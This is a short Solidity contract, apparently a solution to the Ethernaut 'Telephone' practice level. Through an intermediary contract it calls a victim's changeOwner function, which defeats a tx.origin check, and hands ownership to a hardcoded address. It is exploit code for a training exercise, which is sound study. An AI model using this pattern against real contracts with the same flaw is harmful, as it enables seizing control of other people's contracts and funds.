// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface ITelephone {
    function changeOwner(address _owner) external;
}

contract TelephoneAttack {
    address victim;

    constructor(address _victim) {
        victim = _victim;
    }

    function changeTelephoneOwnerAttack() public {
        ITelephone(victim).changeOwner(0x551C7733E5ff92F5fFFb7d2f78D306176774D218);
    }
}